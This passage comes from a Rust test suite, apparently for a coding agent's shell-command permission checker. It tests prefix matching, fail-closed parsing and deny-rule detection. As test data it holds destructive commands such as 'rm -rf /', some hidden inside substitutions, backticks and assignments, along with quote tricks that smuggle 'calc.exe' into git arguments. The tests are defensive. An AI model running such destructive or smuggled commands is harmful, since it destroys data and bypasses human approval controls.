            "yarn dlx evil",
            "uv run script.py",
            "pip install .",
            "go run .",
            "just build",
            "git \"sub cmd\" arg",
            "start calc",
            "invoke-command script",
            "icm script",
            ". ./evil.sh",
            "source ./evil.sh",
        ] {
            assert!(
                safe_rule_prefix(cmd).is_none(),
                "must not persist a rule for {cmd}"
            );
        }
        assert!(is_shell_tool("pwsh7"));
    }

    #[cfg(windows)]
    #[test]
    fn windows_mid_token_and_trailing_quotes_fail_closed() {
        for cmd in [
            "git status a'b; calc.exe; echo c'd",
            r#"git status a"b; calc.exe; echo c"d"#,
            "git status 'a'b; calc.exe",
            r#"git status "a"b"#,
        ] {
            let eval = check_prefix("git status", cmd);
            assert!(!eval.safe_parse, "{cmd} must fail closed on Windows");
            assert_eq!(verdict_for(eval, true), Verdict::Prompt, "{cmd}");
        }
    }

    #[test]
    fn unparseable_command_best_effort_matches_leading_tokens_and_ignores_assignments() {
        let rm_sub = check_prefix("rm -rf", "rm -rf $(echo /)");
        assert!(!rm_sub.safe_parse);
        assert!(!rm_sub.all_covered);
        assert!(rm_sub.matched, "rm -rf $(echo /) must match rm -rf");

        let unrelated = check_prefix("git push --force", "cargo test 2>&1");
        assert!(!unrelated.safe_parse);
        assert!(!unrelated.all_covered);
        assert!(
            !unrelated.matched,
            "cargo test 2>&1 must NOT match git push --force"
        );

        let assign_rm = check_prefix("rm -rf", "FOO=bar rm -rf /");
        assert!(!assign_rm.safe_parse);
        assert!(
            assign_rm.matched,
            "leading assignment must be ignored so FOO=bar rm -rf / matches rm -rf"
        );

        let chained_assign = check_prefix("rm -rf", "git status && FOO=bar BAZ=1 rm -rf /");
        assert!(!chained_assign.safe_parse);
        assert!(chained_assign.matched);

        let assign_unrelated = check_prefix("git push --force", "FOO=bar cargo test 2>&1");
        assert!(!assign_unrelated.safe_parse);
        assert!(!assign_unrelated.matched);
    }

    #[test]
    fn unparseable_rule_prefix_never_matches() {
        let eval = check_prefix("echo $(id)", "echo $(id)");
        assert_eq!(
            eval,
            PrefixEval {
                matched: false,
                all_covered: false,
                safe_parse: false,
            }
        );

        let compound_rule = check_prefix("git status && rm -rf /", "git status");
        assert_eq!(
            compound_rule,
            PrefixEval {
                matched: false,
                all_covered: false,
                safe_parse: false,
            }
        );
    }

    #[test]
    fn windows_interpreter_paths_and_embedded_deny_segments_fail_closed() {
        // Default `is_dangerous_prefix` / `safe_rule_prefix` follow `host_default()`.
        assert_eq!(
            is_dangerous_prefix(r"C:\Windows\System32\powershell.exe -NoProfile"),
            cfg!(windows)
                || is_dangerous_prefix_with_dialect(
                    r"C:\Windows\System32\powershell.exe -NoProfile",
                    ShellDialect::host_default(),
                )
        );
        if cfg!(windows) {
            assert!(is_dangerous_prefix(
                r"C:\Windows\System32\powershell.exe -NoProfile"
            ));
            assert!(
                safe_rule_prefix(r"C:\Windows\System32\powershell.exe -NoProfile").is_none()
            );
            assert_eq!(
                safe_rule_prefix(r"C:\tools\git.exe status"),
                Some(r"C:\tools\git.exe status".to_string())
            );
        }

        // Double-quoted `$(...)` and backtick substitutions must still expose embedded Deny rules.
        for (dialect, cmd) in [
            (ShellDialect::Posix, r#"echo "$(rm -rf /tmp/x)""#),
            (ShellDialect::Posix, r#"echo "`rm -rf /tmp/x`""#),
            (ShellDialect::PowerShell, "echo a'b; rm -rf /tmp/x"),
            (ShellDialect::Cmd, r#"echo a"b && rm -rf /tmp/x"#),
        ] {
            let eval = check_prefix_for_dialect("rm -rf", cmd, dialect);
            assert!(!eval.safe_parse, "{dialect:?}: {cmd}");
            assert!(eval.matched, "must match deny rule in {dialect:?}: {cmd}");
            assert_eq!(verdict_for(eval, false), Verdict::Deny, "{dialect:?}: {cmd}");
        }
    }

    #[test]
    fn check_prefix_fast_path_token_bounds_whitespace_and_fallbacks() {
        let parsed8 = ParsedCommand::parse_with_dialect("git a b c d e f g h", ShellDialect::Posix);
        assert!(parsed8.check_prefix("git a b c d e f g").matched);
        assert!(parsed8.check_prefix("  git\ta\tb  ").matched);

        let parsed9 = ParsedCommand::parse_with_dialect("git a b c d e f g h i", ShellDialect::Posix);
        assert!(parsed9.check_prefix("git a b c d e f g h").matched);

        for invalid in [" \t ", "if true"] {
            let eval = parsed8.check_prefix(invalid);
            assert!(!eval.matched && !eval.safe_parse, "{invalid:?}");
        }

        let win_parsed = ParsedCommand::parse_with_dialect(r"C:\tools\git.exe status --short", ShellDialect::Cmd);
        assert!(win_parsed.check_prefix(r"C:\tools\git.exe status").matched);
    }
}
